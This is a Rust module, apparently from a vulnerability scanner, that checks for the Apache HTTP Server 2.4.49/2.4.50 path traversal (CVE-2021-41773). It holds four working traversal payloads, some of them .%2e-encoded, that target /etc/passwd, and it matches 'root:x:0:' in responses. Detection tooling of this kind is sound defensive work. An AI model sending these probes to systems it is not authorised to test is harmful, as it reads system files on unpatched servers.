use crate::checks::{probe_paths, Check, Meta, RunContext};
use crate::verdict::CheckResult;

pub struct ApacheTraversal;

static META: Meta = Meta {
    id: "cve-2021-41773",
    cve: "CVE-2021-41773",
    title: "Apache HTTP Server 2.4.49/2.4.50 path traversal",
    description: "Sends encoded traversal probes under /cgi-bin and /icons and looks for the passwd marker in responses.",
};

fn paths() -> Vec<String> {
    vec![
        "/cgi-bin/../../etc/passwd".to_string(),
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd".to_string(),
        "/icons/../../etc/passwd".to_string(),
        "/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd".to_string(),
    ]
}

impl Check for ApacheTraversal {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        probe_paths(ctx, &META, &paths(), &["root:x:0:"])
    }
}
